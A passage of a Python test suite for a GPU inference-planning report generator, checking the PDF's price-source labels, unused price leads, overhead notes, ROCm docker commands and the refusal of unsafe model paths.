    on the engine that has no DOM to discover renderers from: report_strings()
    already walks the whole reportlab story (every Paragraph, table cell and
    bullet — see story_strings()'s docstring), so "every string the PDF
    would show" is the discovery here, the same way "every element the page
    renders" is the discovery on the JS side. price_source_label() is called
    directly rather than re-extracted from source, since this file already
    imports generate_report as a real module."""
    sourced = {"provider": "lambda", "sku": "TEST PLAN", "region": "global", "date": "2026-09-22"}
    cases = [
        ("mixed (real h100-80)", dict(gr.GPUS["h100-80"]), "mixed"),
        ("none recorded (real rtx5090-32)", dict(gr.GPUS["rtx5090-32"]), "none"),
        ("all sourced (synthetic)",
         dict(gr.GPUS["h100-80"], priceSource={"hyper": sourced, "spec": sourced, "spot": sourced}), "all"),
        # h100-80's unsourced spot tier, recorded by hand: the Source line must
        # carry that label for that tier, exactly as price_source_label() renders it.
        ("hand-recorded spot (synthetic)",
         dict(gr.GPUS["h100-80"], priceRecord={"spot": {
             "provider": "RunPod", "sku": "MI300X (Secure Cloud)", "region": "global",
             "date": "2026-09-23", "price": 2.39, "url": "https://www.runpod.io/gpu-models/mi300x"}}), "mixed"),
    ]
    # A dollar figure, or the dedicated provenance line: reportlab's cost
    # table is plain strings per cell, so the tier's price ("$12.30") and its
    # source ("Source — Hyperscaler: Azure · ... ") are necessarily two
    # different list elements, unlike the HTML page where a source sub-label
    # sits inside the very same cell as its price. Both shapes are content
    # discovered from the story, not an element position picked by hand.
    cost_line = re.compile(r"\$[\d,]+\.\d{2}|^Source —")
    mixed_sourced_hit = mixed_not_recorded_hit = 0
    for label, card, shape in cases:
        cfg, strings = report_strings(card, 1, bpp=2)
        # A tier's note is the catalog's own sentence about where its figure came
        # from; it names providers and says "price" by design, and it has its own
        # test below. Taken out here, exact text only, so every rule in this sweep
        # still holds for the rest of the PDF; a note changed by one character
        # stays in and meets them.
        for tier in ("hyper", "spec", "spot"):
            note = catalog_note_text(card, tier)
            if note:
                strings = [s.replace(note, " ") for s in strings]
        cost_strings = [s for s in strings if cost_line.search(s)]
        assert cost_strings, f"{label}: no cost figure printed at all — report_strings found nothing"

        # Cold-check finding: generate_report.py used to carry a second
        # composite provider list, in "Notes and assumptions" ("hyperscaler
        # (AWS/GCP/Azure)" etc.) rather than the cost table itself — a T4
        # PDF said "Specialized: not recorded" in the cost section and then
        # named three specialized providers a page later. An earlier version
        # of this test scoped its composite check to cost_strings only and
        # excused that line as "a category description", which is wrong: the
        # requirement is no composite provider list anywhere near a price,
        # full stop, so this checks every string the report prints, not only
        # the ones with a dollar figure on them. Same for calling a sourced
        # price an "estimate" — a dated, attributed figure is not a guess.
        whole_blob = "\n".join(strings)
        for composite in OLD_COMPOSITES:
            assert composite not in whole_blob, (
                f"{label}: the composite provider list ({composite!r}) appears somewhere in the "
                f"PDF, even outside the cost table")
        m = MULTI_PROVIDER.search(whole_blob)
        assert not m, f"{label}: two or more providers named together ({m.group(0)!r}) somewhere in the PDF"
        # The notes carry no cost figure, so cost_strings never sees them, and a
        # sentence there is as much a claim about where a price came from as a
        # cost row is. Round 2 added "Spot prices are from Vast.ai." to the
        # notes of every card, including one with nothing recorded, and brought
        # the composite back inside that sentence in shapes the composite
        # regexes do not match (" and " joined, lowercase). One sentence in the
        # notes mentions price and what it may say is a contract, so it is a
        # literal.
        # Every string but the cost section's own Source line, which is the
        # provenance this sweep checks tier by tier above, and says "no confirmed
        # hourly price" for a null tier by design. The page's rule reads its notes
        # panel only; this one still reads the whole PDF except that line.
        outside = "\n".join(s for s in whole_blob.split("\n") if not s.startswith("Source — "))
        for sentence in re.split(r"(?<=\.)\s+", outside):
            if re.search(r"\bprices?\b", sentence, re.I) and "$" not in sentence:
                assert sentence.strip().lstrip("\u2022 ").startswith((NOTES_PRICE_SENTENCE, NULL_TIER_SENTENCE, LEAD_SENTENCE)), (
                    f"{label}: the PDF says something about price outside the cost table that is "
                    f"not the one sentence it may say — {sentence.strip()[:200]!r}")
        assert "per-board/hr estimates" not in whole_blob, (
            f"{label}: still calls GPU prices \"estimates\" — some tiers are sourced, dated, "
            f"attributed figures, not guesses")

        for s in cost_strings:
            for composite in OLD_COMPOSITES:
                assert composite not in s, (
                    f"{label}: a cost figure's own string still names the old composite "
                    f"provider list ({composite!r}): {s!r}")
            assert not re.search(r"\bNone\b|\bnan\b", s), (
                f"{label}: prints a raw None/nan instead of a source or \"not recorded\": {s!r}")

        blob = "\n".join(cost_strings)
        # Checked per tier, not pooled. A pooled "did any tier's expected
        # string show up anywhere" check is satisfied by ONE correct tier
        # while a different tier on the same card is broken — h100-80's
        # Source line renders all three tiers in one string ("Source —
        # Hyperscaler: ... Specialized: ... Spot: ..."), so a cold-check
        # sabotage that stripped only hyper's date left spec's label intact,
        # the pooled count still went positive, and this test stayed green.
        # Every tier's own expected value must appear, individually.
        # Round-2 cold check: `expected in blob` is membership, so swapping
        # hyper's and spec's labels between tiers left both present and this
        # passed — Lambda's SKU printed under the Azure price. Each tier's
        # label must sit after that tier's OWN name, so the text is cut at the
        # next tier name and the label looked for only in its own segment.
        TIER_NAME = {"hyper": "Hyperscaler:", "spec": "Specialized:", "spot": "Spot:"}
        marks = sorted((blob.index(n), t, len(n)) for t, n in TIER_NAME.items() if n in blob)
        segments = {t: blob[at + ln:(marks[i + 1][0] if i + 1 < len(marks) else len(blob))]
                    for i, (at, t, ln) in enumerate(marks)}
        for tier in ("hyper", "spec", "spot"):
            expected = gr.price_source_label(card, tier)
            where = segments.get(tier, blob)
            assert expected in where, (
                f"{label}/{tier}: expected {expected!r} not found after this tier's own name: "
                f"{where[:300]!r}")
            if expected == "not recorded":
                mixed_not_recorded_hit += 1
            else:
                mixed_sourced_hit += 1
        if shape == "none":
            for p in PROVIDER_NAMES_LIST:
                assert p not in blob, f"{label}: names provider {p!r} with nothing recorded to back it"
    assert mixed_sourced_hit > 0 and mixed_not_recorded_hit > 0, (
        f"the sweep did not exercise both states across every case: "
        f"sourced={mixed_sourced_hit} not-recorded={mixed_not_recorded_hit}")

# One clock per case, scrubbed by shape; two bare dates per case, scrubbed by
# value. Both counts are a contract — see the test below for what a change in
# either one means.
CLOCKS_PER_CASE = 1
BARE_DATES_PER_CASE = 2


def check_the_clock_scrubs_fire_exactly_as_often_as_there_are_clocks():
    """Round-2 cold check: two ways to plant a suite that goes red tomorrow
    with no code change, both invisible on the day they land.

    `golden_clocks()` replaces the cover's generated-at line, and any string
    that is EXACTLY the held date, both by value. Raise the second count —
    render a priceSource read date as its own paragraph and it becomes
    "[today]" too — and the golden records a placeholder where a fixed content
    date belongs; tomorrow that string is a date again and the golden no longer
    matches. Lower the first — draw the footer as "Date: " + today and the
    shape scrub never fires — and the golden records a literal date that stops
    being today at midnight.

    Round 1 was the same failure in its first shape, and it reached master's
    CI. Neither version shows up on the day it is written, so counting is the
    only thing that catches them while someone is still looking."""
    path = os.path.join(os.path.dirname(os.path.abspath(__file__)), "golden", "report.json")
    with open(path) as f:
        golden = json.load(f)
    assert golden, "the report golden is empty"
    bad = []
    for case, recorded in golden.items():
        blob = json.dumps(recorded)
        clocks = blob.count("Generated [date] at [time]")
        bare = blob.count("[today]")
        if clocks != CLOCKS_PER_CASE or bare != BARE_DATES_PER_CASE:
            bad.append(f"{case}: {clocks} clock placeholder(s) (want {CLOCKS_PER_CASE}), "
                       f"{bare} bare-date placeholder(s) (want {BARE_DATES_PER_CASE})")
    assert not bad, (
        "the clock scrubs no longer fire once per clock:\n       " + "\n       ".join(bad)
        + "\n       More bare dates means a content date is being scrubbed as if it were a "
          "clock, and the golden will stop matching tomorrow. Fewer means a clock is being "
          "recorded literally, and the golden will stop matching tomorrow.")

test("the clock scrubs fire exactly as often as the report has clocks",
     check_the_clock_scrubs_fire_exactly_as_often_as_there_are_clocks)


test("the PDF cost section names a source or says \"not recorded\", for every shape",
     check_pdf_cost_section_names_a_source_or_says_not_recorded)


def check_pdf_tier_names_are_bare():
    """The old defect in its most literal form: the tier name column itself
    used to carry the composite list — the cell's whole string used to BE
    "Hyperscaler (AWS/GCP/Azure)". report_strings() surfaces each table cell
    as its own list element (see story_strings()'s _cellvalues walk), so
    membership is exact-match by construction: if the parenthetical were
    still there, the bare name below would not be a member of strings at
    all, it would be missing, which is what a regression here looks like."""
    cfg, strings = report_strings(dict(gr.GPUS["h100-80"]), 1, bpp=2)
    assert "Hyperscaler" in strings, "the PDF cost table lost its Hyperscaler tier name"
    assert "Specialized" in strings, "the PDF cost table lost its Specialized tier name"
    assert "Spot / marketplace" in strings, "the PDF cost table lost its Spot / marketplace tier name"

def check_every_noted_tier_says_why_in_the_pdf():
    """Tier honesty on the artifact that gets forwarded: under the Source line, a
    "Why —" line carries each noted tier's note, verbatim, in tier order, and
    nothing else; a row with no notes has no such line; and no note appears
    anywhere else in the PDF. Every catalog row."""
    shown = 0
    for slug, card in gr.GPUS.items():
        _, strings = report_strings(card, 1, bpp=2)
        notes = [(name, catalog_note_text(card, tier))
                 for name, tier in (("Hyperscaler", "hyper"), ("Specialized", "spec"), ("Spot", "spot"))]
        want = [f"{name}: {note}" for name, note in notes if note]
        why = [s for s in strings if s.startswith("Why — ")]
        if want:
            shown += len(want)
            assert why == ["Why — " + " ".join(want)], f"{slug}: the Why line is {why!r}, expected {want!r}"
            src = next(i for i, s in enumerate(strings) if s.startswith("Source — "))
            assert strings[src + 1] == why[0], f"{slug}: the Why line does not sit under the Source line"
            for _, note in notes:
                if note:
                    assert sum(s.count(note) for s in strings) == 1, f"{slug}: a note appears more than once"
        else:
            assert not why, f"{slug}: a row with no notes has a Why line: {why!r}"
    assert shown >= 20, f"only {shown} noted tiers reached the PDF — the check above checked almost nothing"

test("every tier the catalog notes says why in the PDF, verbatim, under the Source line, and nowhere else",
     check_every_noted_tier_says_why_in_the_pdf)


def lead_line(name, lead):
    """A lead as the PDF prints it, written out here as the contract."""
    return (f"{name} — Lead, not used: {lead['provider']} lists ${lead['price']:.2f}/hr (read {lead['date']}, "
            f"{lead['url']}). {lead['why']}" + (f" About {lead['provider']}: {lead['about']}" if lead.get("about") else ""))


# A card with a lead on every tier, which the catalog doesn't have: its leads sit on
# spec and spot, so a PDF that dropped the hyperscaler's leads passed. A card with no
# price in any tier, each lead at its own figure.
EVERY_TIER_LEADS = ("mi210-64 (a lead on every tier)", dict(gr.GPUS["mi210-64"], priceLead={
    tier: [{"provider": f"Lead{i}", "price": 1.51 + i / 100, "url": f"https://lead{i}.example/p",
            "date": "2026-09-23", "why": f"Not confirmed ({tier})."}]
    for i, tier in enumerate(("hyper", "spec", "spot"))}))
# Board counts a lead is held out of the figures at: one board, two (a lead once
# reached the per-board cell at exactly two, and only the golden saw it), odd, four
# (and at four and above, which a sweep of one and three missed), and odd above eight.
LEAD_BOARDS = (1, 2, 3, 4, 9)
# Board counts a PDF check samples from the page's own range, since a PDF per count
# is too slow to sweep all of them: every count from one to nine (one board, and past
# the eight where the cluster changes), each power of two and the count after it, and
# the page's maximum. A check on the page's side sweeps every count.
PAGE_MAX_BOARDS = int(re.search(r'max="(\d+)"[^>]*id="gpu-count"',
                                open(os.path.join(ROOT, "index.html"), encoding="utf-8").read()).group(1))
BOARD_SAMPLE = sorted(({*range(1, 10), PAGE_MAX_BOARDS}
                       | {2 ** k + extra for k in range(4, PAGE_MAX_BOARDS.bit_length()) for extra in (0, 1)})
                      & set(range(1, PAGE_MAX_BOARDS + 1)))


def check_a_lead_changes_no_figure_in_the_pdf():
    """The owner's rule for Runcrate, and for every lead since: shown, never used as
    a price. Take a lead out of the catalog and compute() returns exactly what it
    did, and the PDF loses the lead's own lines and its sentence in the notes, and
    nothing else. Every catalog row that carries a lead at each of LEAD_BOARDS, and a
    card with a lead on every tier at each of BOARD_SAMPLE's counts: a lead's price in
    the per-board cell at exactly five boards, or at seventeen and more, passed a sweep
    of LEAD_BOARDS alone."""
    names = {"hyper": "Hyperscaler", "spec": "Specialized", "spot": "Spot"}
    rows = [(slug, card) for slug, card in gr.GPUS.items() if card.get("priceLead")]
    assert len(rows) >= 3, f"only {len(rows)} catalog rows carry a lead — this checks too little"
    for slug, card in rows + [EVERY_TIER_LEADS]:
        bare = {k: v for k, v in card.items() if k != "priceLead"}
        for boards in (BOARD_SAMPLE if slug == EVERY_TIER_LEADS[0] else LEAD_BOARDS):
            cfg_lead, with_lead = report_strings(card, boards, bpp=2)
            cfg_bare, without = report_strings(bare, boards, bpp=2)
            assert gr.compute(cfg_lead) == gr.compute(cfg_bare), f"{slug} x{boards}: a lead changed what compute() returns"
            lines = [lead_line(names[tier], lead) for tier, leads in card["priceLead"].items() for lead in leads]
            for line in lines:
                assert with_lead.count(line) == 1, f"{slug} x{boards}: the lead line appears {with_lead.count(line)} times"
            rest = [s for s in with_lead if s not in lines]
            rest = [s.replace(LEAD_SENTENCE, "").rstrip() if LEAD_SENTENCE in s else s for s in rest]
            rest = [s for s in rest if s.strip("\u2022 ")]
            assert rest == [s for s in without if s.strip("\u2022 ")], (
                f"{slug} x{boards}: with its lead taken out of the text, the PDF still differs from the catalog without it")
            for tier, leads in card["priceLead"].items():
                for lead in leads:
                    figure = f"${lead['price']:.2f}"
                    assert not any(figure in s for s in rest), f"{slug} x{boards}: the lead's figure appears outside the lead"

test("a lead changes no figure in the PDF: every row with one reports identically without it, but for the lead",
     check_a_lead_changes_no_figure_in_the_pdf)


def check_the_pdf_shows_leads_only_on_tiers_with_no_price():
    """A lead stands beside a tier that has no price, and a price is the answer
    wherever there is one. The page's tests held that and the PDF's didn't: its
    lead list lost the no-price gate and nothing noticed. A lead put on a priced
    tier of each card that has one, which the catalog tests refuse."""
    checked = 0
    for slug, card in gr.GPUS.items():
        for tier in ("hyper", "spec", "spot"):
            if card[tier] is None:
                continue
            lead = {"provider": "X", "price": 9.87, "url": "https://x.example/p", "date": "2026-09-23", "why": "Test."}
            priced = dict(card, priceLead={tier: [lead]})
            assert gr.price_leads(priced, tier) == [], f"{slug}/{tier}: a lead on a priced tier is listed"
            cfg, strings = report_strings(priced, 1, bpp=2)
            assert not any("Lead, not used" in s or "$9.87" in s for s in strings), (
                f"{slug}/{tier}: the PDF shows a lead beside a price")
            checked += 1
    assert checked >= 20, f"only {checked} priced tiers checked"

test("the PDF shows a lead only beside a tier with no price", check_the_pdf_shows_leads_only_on_tiers_with_no_price)


def check_the_pdf_explains_leads_on_every_card_that_shows_one():
    """The notes' sentence on leads, exactly where a tier shows one: every catalog
    row, and a card with a single lead on each tier in turn. On the page it was
    once gated on the specialized tier alone, and only the golden saw it."""
    lead = {"provider": "L", "price": 1.5, "url": "https://l.example/p", "date": "2026-09-23", "why": "Not confirmed."}
    cases = list(gr.GPUS.items()) + [(f"mi210-64 (a lead on {tier} only)", dict(gr.GPUS["mi210-64"], priceLead={tier: [lead]}))
                                     for tier in ("hyper", "spec", "spot")]
    shown = 0
    for slug, card in cases:
        cfg, strings = report_strings(card, 1, bpp=2)
        shows = any(card[tier] is None and (card.get("priceLead") or {}).get(tier) for tier in ("hyper", "spec", "spot"))
        assert any(LEAD_SENTENCE in s for s in strings) == shows, (
            f"{slug}: the PDF's notes {'lack' if shows else 'carry'} the sentence explaining leads")
        shown += shows
    assert shown >= 5, f"only {shown} cards showed a lead"

test("the PDF's notes explain leads on every card that shows one, and on no other",
     check_the_pdf_explains_leads_on_every_card_that_shows_one)


def check_the_pdf_shows_no_note_beside_a_reading_or_a_hand_record():
    """A tier with an automated reading or a hand record has its answer, and a note
    beside it would contradict it. The catalog tests refuse the shape, so it is
    built here: every answered tier in the catalog, with a note slipped in. The
    page tested a reading once, and the PDF neither."""
    note = {"reason": "A note that should not show.", "checked": "2026-09-23"}
    kinds = set()
    for slug, card in gr.GPUS.items():
        for tier in ("hyper", "spec", "spot"):
            kind = ("reading" if (card.get("priceSource") or {}).get(tier)
                    else "hand record" if (card.get("priceRecord") or {}).get(tier) else None)
            if not kind:
                continue
            kinds.add(kind)
            noted = dict(card, priceNote=dict(card.get("priceNote") or {}, **{tier: note}))
            assert gr.price_note_text(noted, tier) == "", f"{slug}/{tier}: a note beside a {kind}"
            cfg, strings = report_strings(noted, 1, bpp=2)
            assert not any(note["reason"] in s for s in strings), f"{slug}/{tier}: the PDF shows a note beside a {kind}"
    assert kinds == {"reading", "hand record"}, f"the catalog no longer has both kinds of answered tier: {kinds}"

test("the PDF shows no note beside a reading or a hand record", check_the_pdf_shows_no_note_beside_a_reading_or_a_hand_record)


def check_the_pdf_prints_the_overhead_it_charges_in_the_vendors_words():
    """The PDF's two overhead notes, held to the figures compute() charges and to
    the card's own runtime. The context allowance is "CUDA context" on NVIDIA,
    and on AMD an allowance set for CUDA and not measured on ROCm. The peer
    buffers are NCCL's or RCCL's, at the figure compute() charged per extra
    device, read back from its total, not from source. Every catalog card, at
    one, two and three boards, over each link it can have."""
    checked = 0
    for slug, card in gr.GPUS.items():
        for nvlink in ((True, False) if gr.supports_nvlink(card) else (False,)):
            for boards in (1, 2, 3):
                cfg, _ = report_strings(card, boards, bpp=2)
                cfg = dict(cfg, nvlink=nvlink)
                strings = story_strings(cfg)
                blob = "\n".join(strings)
                c = gr.compute(cfg)
                dc = gr.device_count_for(cfg)
                amd = card["vendor"] == "amd"
                where = f"{slug} x{boards}, {'NVLink' if nvlink else 'no NVLink'}"
                cuda = "VRAM estimates include ~1.5 GB CUDA context overhead per device."
                rocm = ("VRAM estimates include ~1.5 GB per device for the runtime context: an allowance set "
                        "for CUDA, not measured on ROCm.")
                assert (rocm in blob, cuda in blob) == ((True, False) if amd else (False, True)), (
                    f"{where}: the context note is not the {'ROCm' if amd else 'CUDA'} one")
                lib, other = ("RCCL", "NCCL") if amd else ("NCCL", "RCCL")
                assert other not in blob, f"{where}: the PDF names {other} on a card that uses {lib}"
                if dc > 1:
                    charged = round((c["total_oh"] - 1.5 * dc) / (dc - 1), 1)
                    want = f"{lib} buffers add ~{charged} GB per device peer connection."
                    assert want in blob, f"{where}: the math charges {charged} GB per extra device; wanted {want!r}"
                    # And the charge itself, as the contract: both engines charging 0.3 off
                    # NVLink, alike, agreed with each other and with their notes.
                    link = cfg["nvlink"] and gr.supports_nvlink(card)
                    assert charged == (0.3 if link else 0.2), (
                        f"{where}: compute() charges {charged} GB per extra device; the contract is "
                        f"{0.3 if link else 0.2} {'over NVLink' if link else 'off NVLink'}")
                    # Each device's own overhead charges the same buffer. It carried its own
                    # copy of the constants once, and 0.3 there off NVLink passed.
                    per_device = round(c["per_oh"] - 1.5, 1)
                    assert per_device == (0.3 if link else 0.2), (
                        f"{where}: each device's overhead charges {per_device} GB for peer buffers")
                    checked += 1
                else:
                    assert "buffers add" not in blob, f"{where}: one device, and the PDF describes peer buffers"
                    assert c["per_oh"] == 1.5, f"{where}: one device, and its overhead charges peer buffers"
    assert checked >= 30, f"only {checked} multi-device reports were checked"
    # And every AMD card at BOARD_SAMPLE's counts: the AMD wording once held only up to
    # three boards, where the loop above stops.
    swept = 0
    for slug, card in gr.GPUS.items():
        if card["vendor"] != "amd":
            continue
        for boards in BOARD_SAMPLE:
            cfg = dict(gr.arch_fields(gr.PRESETS["llama31-70b"]), ctx=8192, conc=16, n_gpu=boards, gpu=card,
                       nvlink=False, kv_bpp=2, vendor="amd", perfKey=card["perfKey"], hf_model="m",
                       model_name="M", bpp=2)
            blob = "\n".join(story_strings(cfg))
            dc = gr.device_count_for(cfg)
            where = f"{slug} x{boards}"
            assert ("VRAM estimates include ~1.5 GB per device for the runtime context: an allowance set "
                    "for CUDA, not measured on ROCm.") in blob and "CUDA context" not in blob, (
                f"{where}: the context note is not the ROCm one")
            assert "NCCL" not in blob, f"{where}: the PDF names NCCL on an AMD card"
            assert ("RCCL buffers add ~0.2 GB per device peer connection." in blob) == (dc > 1), (
                f"{where}: the PDF's RCCL line, over {dc} device(s)")
            swept += 1
    assert swept == len(BOARD_SAMPLE) * sum(c["vendor"] == "amd" for c in gr.GPUS.values()), swept

test("the PDF prints the overhead compute() charges, in the words of the card's own runtime",
     check_the_pdf_prints_the_overhead_it_charges_in_the_vendors_words)


def check_the_pdf_runs_rocm_cards_in_vllms_image_and_says_what_else_they_need():
    """The PDF's side of the ROCm contract. On an AMD card, the command is vLLM's
    own ROCm image at the pinned release, with AITER on exactly where the target
    has it. Under the command, a "Running on ROCm" block carries exactly the lines
    that apply, in order, each with its source as an address. Which lines apply is
    re-derived here from the plan, not taken from generate_report.py. On an NVIDIA
    card there is none of it. Every catalog card, every --prec value
    from_cli_args() knows, both KV types, one and two boards."""
    L = gr.ROCM["lines"]
    arch_of = {"gfx90a": (False, False), "gfx942": (True, False), "gfx1100": (False, True)}   # (aiter, fp8KvUnverified)
    shown = 0
    for slug, card in gr.GPUS.items():
        for token, quant in prec_quant_pairs():
            for fp8_kv in (False, True):
                for ngpu in (1, 2):
                    args = cli_args_for("llama31-8b")
                    args.gpu, args.prec, args.fp8_kv, args.ngpu = slug, token, fp8_kv, ngpu
                    if card["vendor"] == "amd" and card["gfx"] != "gfx942" and quant == "fp8":
                        try:
                            gr.from_cli_args(args)
                        except gr.PlanRefused:
                            continue
                        raise AssertionError(f"{slug} --prec {token}: FP8 weights on {card['gfx']} were planned, not refused")
                    cfg = gr.from_cli_args(args)
                    c = gr.compute(cfg)
                    strings = story_strings(cfg)
                    where = f"{slug} --prec {token} fp8_kv={fp8_kv} x{ngpu}"
                    if card["vendor"] != "amd" or not c["fits"]:
                        assert "<b>Running on ROCm</b>" not in strings, f"{where}: a ROCm block where none applies"
                        if card["vendor"] != "amd":
                            assert not any("docker run" in s for s in strings), f"{where}: an NVIDIA card got the ROCm command"
                        continue
                    aiter, kv_unverified = arch_of[card["gfx"]]
                    want = [L["image"], L["wheels"], L["hip"], L["hipBoth"]]
                    want += [L["gcd"]] if card["devices"] > 1 else []
                    want += [L["aiterOn"], L["aiterDefault"]] if aiter else [L["aiterOff"]]
                    want += [] if card["gfx"] == "gfx942" else [L["fp8Weights"]]
                    want += [L["awqDocs"], L["awqSource"]] if quant in ("awq", "gptq") else []
                    want += [L["gguf"]] if quant == "gguf" else []
                    want += [L["kvUnverified"]] if fp8_kv and kv_unverified else []
                    want += [L["more"]]
                    at = strings.index("<b>Running on ROCm</b>")
                    got = strings[at + 1: at + 1 + len(want)]
                    assert got == [text.replace("`", "") + f" (source: {source})" for text, source in want], (
                        f"{where}: the ROCm block is {got!r}")
                    after = strings[at + 1 + len(want)] if at + 1 + len(want) < len(strings) else ""
                    assert "(source: https://github.com/vllm-project" not in after, (
                        f"{where}: the ROCm block has a line beyond the ones that apply: {after!r}")
                    # reportlab stores each command line without its leading spaces.
                    assert "docker run --rm \\" in strings and "vllm/vllm-openai-rocm:v0.30.0 \\" in strings, (
                        f"{where}: the command is not vLLM's ROCm image")
                    assert ("--env VLLM_ROCM_USE_AITER=1 \\" in strings) == aiter, (
                        f"{where}: AITER is not exactly where the target has it")
                    # The command's own lines; the guidance names CUDA_VISIBLE_DEVICES to say it no longer applies.
                    start = strings.index("docker run --rm \\")
                    end = next(i for i in range(start, len(strings)) if "--max-model-len" in strings[i])
                    assert not any(bad in s for s in strings[start:end + 1] for bad in ("vllm serve", "CUDA_VISIBLE_DEVICES", "rocm/vllm")), (
                        f"{where}: the ROCm command says vllm serve, CUDA_VISIBLE_DEVICES or rocm/vllm")
                    shown += 1
    assert shown >= 50, f"only {shown} AMD plans reached the PDF"

test("an AMD card's PDF runs vLLM's own ROCm image and says what else it needs, each line with its source",
     check_the_pdf_runs_rocm_cards_in_vllms_image_and_says_what_else_they_need)


# Local model paths, generated rather than listed: roots in and out of /opt, crossed
# with tails that carry dots, dashes, underscores, a hidden directory and deep nesting.
# Three listed paths let a mount skip any path with a dot, or deeper than four levels.
LOCAL_MODEL_PATHS = [f"{root}/{tail}"
                     for root in ("/opt", "/mnt/nfs", "/data", "/home/user/.cache/huggingface/hub", "/srv/models.d", "")
                     for tail in ("llama-8b", "llama-3.1-8b", "checkpoint_v2.1", "models--meta-llama--Llama-3.1-8B/snapshots/0123abc",
                                  "Llama-3.1-8B-Instruct-Q4_K_M.gguf", "a/b/c/d/e/f")]
HUB_MODEL_IDS = ["meta-llama/Llama-3.1-8B-Instruct", "org/model.v2", "Qwen/Qwen3-8B"]


def check_a_local_model_is_mounted_wherever_it_lives():
    """The ROCm command mounts a local model path at the same path, so the container
    can read the weights: the air-gapped case a JSON config's hf_model exists for.
    The tests used only /opt/models/..., and a mount made only under /opt passed;
    then three listed paths, and a mount skipping paths with a dot passed. Every AMD
    card, through the JSON path a local model arrives by, with every generated local
    path and every hub id."""
    mounted = 0
    for slug, row in gr.GPUS.items():
        if row["vendor"] != "amd":
            continue
        with tempfile.NamedTemporaryFile("w", suffix=".json", delete=False) as f:
            json.dump({"preset": "llama31-8b", "gpu": slug, "hf_model": "/opt/models/YourModel", "bpp": 2}, f)
        try:
            cfg = gr.from_json(f.name)
        finally:
            os.unlink(f.name)
        comp = gr.compute(cfg)
        for path in LOCAL_MODEL_PATHS + HUB_MODEL_IDS:
            cmd = gr.build_vllm_cmd(dict(cfg, hf_model=path), comp).split("\n")
            if cmd[0].startswith("#"):
                break
            local, q = path.startswith("/"), shlex.quote(path)
            assert (f"    -v {q}:{q} \\" in cmd) == local, (slug, path, cmd)
            mounted += local
    assert mounted >= 3 * len(LOCAL_MODEL_PATHS), f"only {mounted} local paths reached a command"

test("a local model is mounted into the ROCm container wherever it lives, and a hub id is not",
     check_a_local_model_is_mounted_wherever_it_lives)


# Model paths, generated from their parts: every start a path can have, crossed with
# bodies that carry a dot, a dash, a space, a ~ inside, a hidden directory, deep
# nesting, a trailing / and a doubled one, plus the bare forms and every path the
# mount test plans. Two cold checks found shapes a listed set had left out: a bare ~,
# $MODEL with no /, a dotted three-part relative path, absolute paths with a ~ or a
# space inside, then models/llama/, a//b, x$ and a path with both a ~ and a $.
PATH_STARTS = ("", "/", "/opt/", "~", "~/", "~user/", "./", "../", "$HOME/", "${HOME}/", "/data/$USER/", "-", "--")
PATH_BODIES = ("m", "a\tb", "line\nbreak", "nb\u00a0sp", "del\x7fx", "llama-3.1-8b", "model.gguf", "my models/llama", "a~b/c", ".hidden/m",
               "models/llama/x.gguf", "a/b/c/d/e/f", "models/llama/", "a//b")
BARE_PATHS = ("~", ".", "..", "$MODEL", "${MODEL}", "x$", "~/$HOME/m", "gpt2", "org/model.v2", "models/",
              "", "-", "-8b", "-$X", "-a/b/c")
MODEL_PATHS = sorted({start + body for start in PATH_STARTS for body in PATH_BODIES}
                     | set(BARE_PATHS) | set(LOCAL_MODEL_PATHS) | set(HUB_MODEL_IDS))
# Whitespace round a path, as a JSON config or a typed answer might carry it: every
# character str.strip() trims, derived, one side each in turn, and a mixed run on both
# sides. The paddings were a space, a tab and a newline, so a trim that kept a carriage
# return passed on both routes.
WHITESPACE = "".join(filter(str.isspace, map(chr, range(sys.maxunicode + 1))))
PATH_PADDINGS = ("{}", " \t{} \r\n", *(c + "{}" if n % 2 else "{}" + c for n, c in enumerate(WHITESPACE)))
# The refusal's words, as the contract: why, by kind of path, and the fix. A path
# with both a shell variable and a leading ~ is refused for the variable.
MODEL_PATH_REASONS = {
    "variable": "names a shell variable, which the printed command quotes, so the GPU server never expands it",
    "tilde": "starts with ~, which the printed command quotes, so the GPU server never expands it",
    "relative": ("is relative, so it depends on the directory the command runs from, and inside "
                 "the ROCm container that is /vllm-workspace"),
    "empty": "is empty",
    "dash": "starts with -, so vLLM would read it as an option",
    "control": ("holds a control character or whitespace other than a plain space, which the printed "
                "command cannot carry intact"),
}
MODEL_PATH_FIX = "Give its absolute path on the GPU server instead, for example /opt/models/<name>."
# What JavaScript's \s matches (ECMAScript's WhiteSpace and LineTerminator), which the page's
# field refuses too, so the report refuses it as well.
JS_WHITESPACE = "\t\n\x0b\x0c\r \xa0\u1680\u2000\u2001\u2002\u2003\u2004\u2005\u2006\u2007\u2008\u2009\u200a\u2028\u2029\u202f\u205f\u3000\ufeff"
# Every character a model path may not hold, derived: Unicode's control characters
# (category Cc, so U+0080 to U+009F as well as the ASCII ones), and whatever Python or
# JavaScript calls whitespace, but a plain space.
REFUSED_PATH_CHARS = sorted({c for c in map(chr, range(sys.maxunicode + 1)) if unicodedata.category(c) == "Cc"} | set(JS_WHITESPACE) - {" "}
                            | {c for c in map(chr, range(sys.maxunicode + 1)) if c.isspace() and c != " "})
REFUSED_PATH_SET = set(REFUSED_PATH_CHARS)


def path_kind(path):
    """The requirement, restated: the reason a path is refused for, or None when it is
    planned. A shell variable anywhere, then a control character or whitespace but a plain
    space anywhere, a leading ~, or a relative path (., .., ./ or
    ../ first, or three or more parts) is refused; an absolute path, or a name with at
    most one / (a Hugging Face id's shape), is planned. An empty path, and one starting
    with - (vLLM would read it as an option), are refused too."""
    if not path:
        return "empty"
    if "$" in path:
        return "variable"
    if any(c in REFUSED_PATH_SET for c in path):
        return "control"
    if path.startswith("/"):
        return None
    if path.startswith("-"):
        return "dash"
    if path.startswith("~"):
        return "tilde"
    if path in (".", "..") or path.startswith(("./", "../")) or len(path.split("/")) >= 3:
        return "relative"
    return None


def model_path_refusal(path):
    kind = path_kind(path)
    return f"The model path {path!r} {MODEL_PATH_REASONS[kind]}. {MODEL_PATH_FIX}" if kind else None


def check_the_generated_model_paths_cover_every_kind():
    """The generated set holds each kind many times over, and every shape a past
    round found missing."""
    counts = {kind: sum(path_kind(p) == kind for p in MODEL_PATHS) for kind in (*MODEL_PATH_REASONS, None)}
    # An empty path is one path; its whitespace-only forms come from PATH_PADDINGS.
    assert all(n >= (1 if kind == "empty" else 5) for kind, n in counts.items()), counts
    for shape in ("", "-8b", "--m", "-$X", "~", "$MODEL", "x$", "~/$HOME/m", "models/llama/x.gguf", "models/llama/", "a//b",
